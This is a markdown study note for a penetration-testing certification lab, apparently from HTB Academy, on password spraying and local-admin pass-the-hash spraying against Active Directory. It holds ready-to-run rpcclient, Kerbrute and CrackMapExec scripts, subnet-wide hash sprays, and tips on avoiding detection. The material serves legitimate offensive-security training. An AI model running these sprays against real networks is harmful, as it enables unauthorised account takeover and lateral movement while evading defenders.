---
tags:
  - cpts
  - active-directory
  - password-spraying
  - kerbrute
  - crackmapexec
  - rpcclient
  - linux
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🌧️ Internal Password Spraying - from Linux

> [!ABSTRACT] Overview
> Password spraying is one of the most effective methods for gaining initial domain credentials in Active Directory environments. This technique involves testing a small number of common passwords against a large list of usernames, staying below account lockout thresholds while maximizing the chance of success.

---

## 🎯 Attack Methodology

> [!CAUTION] Critical Prerequisites
> - **Password Policy Knowledge:** Essential for safe execution (must know lockout threshold).
> - **Valid User List:** Accurate username enumeration must be completed first.
> - **Lockout Threshold:** Must stay below the limit (typically 3-5 attempts).
> - **Attack Timing:** Space attempts based on the lockout observation window duration.

> [!INFO] Attack Flow
> 1. **User List Preparation:** Clean, validated username list.
> 2. **Password Selection:** Common, policy-compliant passwords.
> 3. **Attack Execution:** Systematic credential testing.
> 4. **Success Validation:** Verify discovered credentials.
> 5. **Documentation:** Log all activities and results for reporting.

---

## 🔧 rpcclient Password Spraying

> [!INFO] Basic Methodology
> - **Success Indicator:** Look for `Authority Name` in the response.
> - **Bash One-Liner:** Efficient automation approach using a `for` loop.
> - **Filtering:** Use `grep` to filter for successful authentications only.

> [!EXAMPLE] Single Password Spray (One-Liner)
> ```bash
> # Basic rpcclient password spray
> for u in $(cat valid_users.txt); do 
>     rpcclient -U "$u%Welcome1" -c "getusername;quit" 172.16.5.5 | grep Authority
> done
> ```

> [!QUOTE] Example Successful Output
> ```text
> Account Name: tjohnson, Authority Name: INLANEFREIGHT
> Account Name: sgage, Authority Name: INLANEFREIGHT
> ```

> [!EXAMPLE] Enhanced Script with Logging
> ```bash
> #!/bin/bash
> # Enhanced password spraying with logging
> 
> DC_IP="172.16.5.5"
> USERLIST="valid_users.txt"
> PASSWORD="Welcome1"
> LOGFILE="spray_results_$(date +%Y%m%d_%H%M%S).log"
> 
> echo "[$(date)] Starting password spray against $DC_IP" | tee -a $LOGFILE
> echo "[$(date)] Testing password: $PASSWORD" | tee -a $LOGFILE
> 
> for user in $(cat $USERLIST); do
>     echo "[$(date)] Testing user: $user" >> $LOGFILE
>     result=$(rpcclient -U "$user%$PASSWORD" -c "getusername;quit" $DC_IP 2>/dev/null)
>     
>     if echo "$result" | grep -q "Authority"; then
>         echo "[SUCCESS] $user:$PASSWORD" | tee -a $LOGFILE
>         echo "$result" >> $LOGFILE
>     fi
> done
> 
> echo "[$(date)] Password spray completed" | tee -a $LOGFILE
> ```

---

## 🎫 Kerbrute Password Spraying

> [!ATTENTION] Key Advantages
> - **Speed:** Fastest password spraying method (multithreaded).
> - **Stealth:** Minimal event generation (only generates Kerberos pre-auth failures, not standard Windows logon failures).
> - **Kerberos-Based:** Uses the native authentication protocol directly against the KDC.
> - **Clear Output:** Easy to identify successful logins.

> [!EXAMPLE] Basic Kerbrute Spraying
> ```bash
> # Single password spray
> kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 valid_users.txt Welcome1
> 
> # Save results to file
> kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 valid_users.txt Welcome1 -o spray_results.txt
> 
> # Verbose output
> kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 valid_users.txt Welcome1 -v
> ```

> [!QUOTE] Example Kerbrute Output
> ```text
> 2022/02/17 22:57:12 >  Using KDC(s):
> 2022/02/17 22:57:12 >  	172.16.5.5:88
> 
> 2022/02/17 22:57:12 >  [+] VALID LOGIN:	 sgage@inlanefreight.local:Welcome1
> 2022/02/17 22:57:12 >  Done! Tested 57 logins (1 successes) in 0.172 seconds
> ```

> [!EXAMPLE] Multiple Password Spraying Script (with Delays)
> ```bash
> #!/bin/bash
> PASSWORDS=("Welcome1" "Password1" "Company123" "Spring2024!")
> USERLIST="valid_users.txt"
> DOMAIN="inlanefreight.local"
> DC="172.16.5.5"
> DELAY=35  # Minutes between sprays (based on lockout policy)
> 
> for password in "${PASSWORDS[@]}"; do
>     echo "[$(date)] Testing password: $password"
>     kerbrute passwordspray -d $DOMAIN --dc $DC $USERLIST $password -o "spray_$password.txt"
>     
>     if grep -q "VALID LOGIN" "spray_$password.txt"; then
>         echo "[SUCCESS] Found valid credential with password: $password"
>         grep "VALID LOGIN" "spray_$password.txt"
>     fi
>     
>     # Wait between attempts (except for last password)
>     if [ "$password" != "${PASSWORDS[-1]}" ]; then
>         echo "[$(date)] Waiting $DELAY minutes before next spray..."
>         sleep ${DELAY}m
>     fi
> done
> ```

---

## 🔨 CrackMapExec (NetExec) Password Spraying

> [!INFO] Key Features
> - **SMB-Based:** Uses SMB protocol for authentication (generates Event ID 4625).
> - **Bulk Testing:** Efficient user list processing.
> - **Immediate Validation:** Built-in credential verification and access checking (e.g., `Pwn3d!`).

> [!EXAMPLE] Basic CrackMapExec Spraying
> ```bash
> # Single password against user list
> crackmapexec smb 172.16.5.5 -u valid_users.txt -p Welcome1 | grep +
> 
> # Validate discovered credentials
> crackmapexec smb 172.16.5.5 -u avazquez -p Password123
> ```

> [!QUOTE] Example Successful Output
> ```text
> SMB         172.16.5.5      445    ACADEMY-EA-DC01  [+] INLANEFREIGHT.LOCAL\avazquez:Password123 
> ```

---

## 🏠 Local Administrator Password Reuse

> [!ATTENTION] Attack Concept
> Local administrator accounts often have the same password (or NTLM hash) across multiple systems due to gold images, management ease, or legacy practices. Spraying local admin hashes is a highly effective lateral movement technique.

> [!EXAMPLE] Hash-Based Spraying (Pass-the-Hash)
> ```bash
> # Local admin hash spraying across subnet
> # CRITICAL: Use --local-auth to prevent domain account lockouts!
> crackmapexec smb --local-auth 172.16.5.0/23 -u administrator -H 88ad09182de639ccc6579eb0849751cf | grep +
> ```

> [!QUOTE] Example Output
> ```text
> SMB         172.16.5.50     445    ACADEMY-EA-MX01  [+] ACADEMY-EA-MX01\administrator 88ad09182de639ccc6579eb0849751cf (Pwn3d!)
> SMB         172.16.5.25     445    ACADEMY-EA-MS01  [+] ACADEMY-EA-MS01\administrator 88ad09182de639ccc6579eb0849751cf (Pwn3d!)
> ```

> [!EXAMPLE] Comprehensive Local Admin Hunting Script
> ```bash
> #!/bin/bash
> HASH="88ad09182de639ccc6579eb0849751cf"
> SUBNETS=("172.16.5.0/24" "172.16.4.0/24" "10.10.10.0/24")
> ACCOUNTS=("administrator" "admin" "localadmin")
> 
> for subnet in "${SUBNETS[@]}"; do
>     for account in "${ACCOUNTS[@]}"; do
>         crackmapexec smb --local-auth $subnet -u $account -H $HASH --threads 50 | grep '\[+\]' | tee -a "local_admin_reuse.log"
>     done
> done
> ```

> [!WARNING] Important Flags for Local Auth
> - `--local-auth`: **Crucial.** Authenticates locally to the SAM database instead of the domain. Prevents domain account lockouts if the hash is wrong.
> - `-H`: Uses NTLM hash instead of cleartext password.

---

## 🎯 HTB Academy Lab Walkthrough

> [!SUCCESS] Lab Question & Solution
> **Question:** *"Find the user account starting with the letter 's' that has the password Welcome1. Submit the username as your answer."*
> 
> **Step 1: Gather User List**
> ```bash
> # Use enum4linux to gather usernames
> enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > validUsers.txt
> ```
> 
> **Step 2: Kerbrute Password Spray (Recommended)**
> ```bash
> kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 validUsers.txt Welcome1
> ```
> 
> **Step 3: Expected Results**
> ```text
> [+] VALID LOGIN: sgage@inlanefreight.local:Welcome1
> Done! Tested 21 logins (1 successes) in 0.061 seconds
> ```
> 
> **✅ Answer:** `sgage`

---

## 📊 Tool Comparison & Security Considerations

> [!CHECK] Tool Comparison Matrix
> | **Tool** | **Speed** | **Stealth** | **Accuracy** | **Best Use Case** |
> |---|---|---|---|---|
> | **rpcclient** | Medium | Medium | High | Script automation, fallback method. |
> | **Kerbrute** | Fast | **High** | High | Large-scale spraying, stealth operations. |
> | **CrackMapExec** | Medium | Low | High | Comprehensive testing, local auth, validation. |

> [!CAUTION] Event Generation & Detection Risk
> | **Tool** | **Event IDs Generated** | **Detection Risk** |
> |---|---|---|
> | **rpcclient** | 4625 (failures), 4624 (success) | Medium |
> | **Kerbrute** | 4768 (TGT requests), 4771 (Pre-auth failed) | **Low** (Does not generate 4625) |
> | **CrackMapExec** | 4625 (failures), 4624 (success), 4648 (explicit logon) | **High** |

> [!INFO] Password Selection Strategy
> **Common Effective Passwords (Policy Compliant):**
> - **Season + Year + Complexity:** `Spring2024!`, `Summer2024!`, `Winter2024!`
> - **Company + Variations:** `CompanyName1`, `CompanyName123`, `CompanyName2024!`
> - **Standard Weak:** `Welcome1`, `Password1`, `Admin123`
> 
> *Ensure passwords meet the 3 out of 4 character type rule (Upper, Lower, Number, Special) if complexity is enabled.*

---

## ⚡ Quick Reference Commands

> [!EXAMPLE] One-Liner Sprays
> ```bash
> # enum4linux user enumeration
> enum4linux -U DC_IP | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > validUsers.txt
> 
> # rpcclient one-liner
> for u in $(cat validUsers.txt); do rpcclient -U "$u%PASSWORD" -c "getusername;quit" DC_IP | grep Authority; done
> 
> # Kerbrute spray (most effective/stealthy)
> kerbrute passwordspray -d domain.local --dc DC_IP validUsers.txt PASSWORD
> 
> # CrackMapExec domain spray
> crackmapexec smb DC_IP -u validUsers.txt -p PASSWORD | grep +
> 
> # Local admin hash spray (Lateral Movement)
> crackmapexec smb --local-auth SUBNET -u administrator -H HASH | grep +
> ```

> [!EXAMPLE] Result Extraction
> ```bash
> # Extract usernames from Kerbrute
> grep "VALID LOGIN" kerbrute_output.txt | awk '{print $4}' | cut -d'@' -f1
> 
> # Extract from CrackMapExec
> grep '\[+\]' cme_output.txt | grep -oP '\\\\[^\\]+\\\\K[^:]+'
> 
> # Extract from rpcclient
> grep "Authority Name" rpc_output.txt | awk '{print $3}' | cut -d',' -f1
> ```

---

## 🔑 Key Takeaways

> [!TLDR] Summary & Best Practices
> **Attack Best Practices:**
> - **Know the Policy:** Essential for safe execution. Never guess the lockout threshold.
> - **Multiple Tools:** Use Kerbrute for stealth, CrackMapExec for validation and local auth.
> - **Proper Timing:** Space attempts to avoid lockouts (e.g., 3 attempts, wait 35 minutes).
> - **Documentation:** Log everything for client reporting and proof of compromise.
> 
> **⚠️ Critical Warnings:**
> - **Never Exceed Lockout Threshold:** Typically 3-5 attempts max. Locking out the CEO or a service account will ruin the engagement.
> - **Avoid High-Value Accounts Initially:** Don't target Domain Admins or service accounts in the first spray to avoid triggering high-priority alerts.
> - **Use `--local-auth`:** When spraying local admin hashes, always use this flag to prevent domain lockouts.
> 
> **Post-Success Actions:**
> 1. **Immediate Validation:** Verify all discovered credentials.
> 2. **Privilege Assessment:** Check user permissions and group memberships (BloodHound/PowerView).
> 3. **Access Expansion:** Use credentials for further enumeration and lateral movement.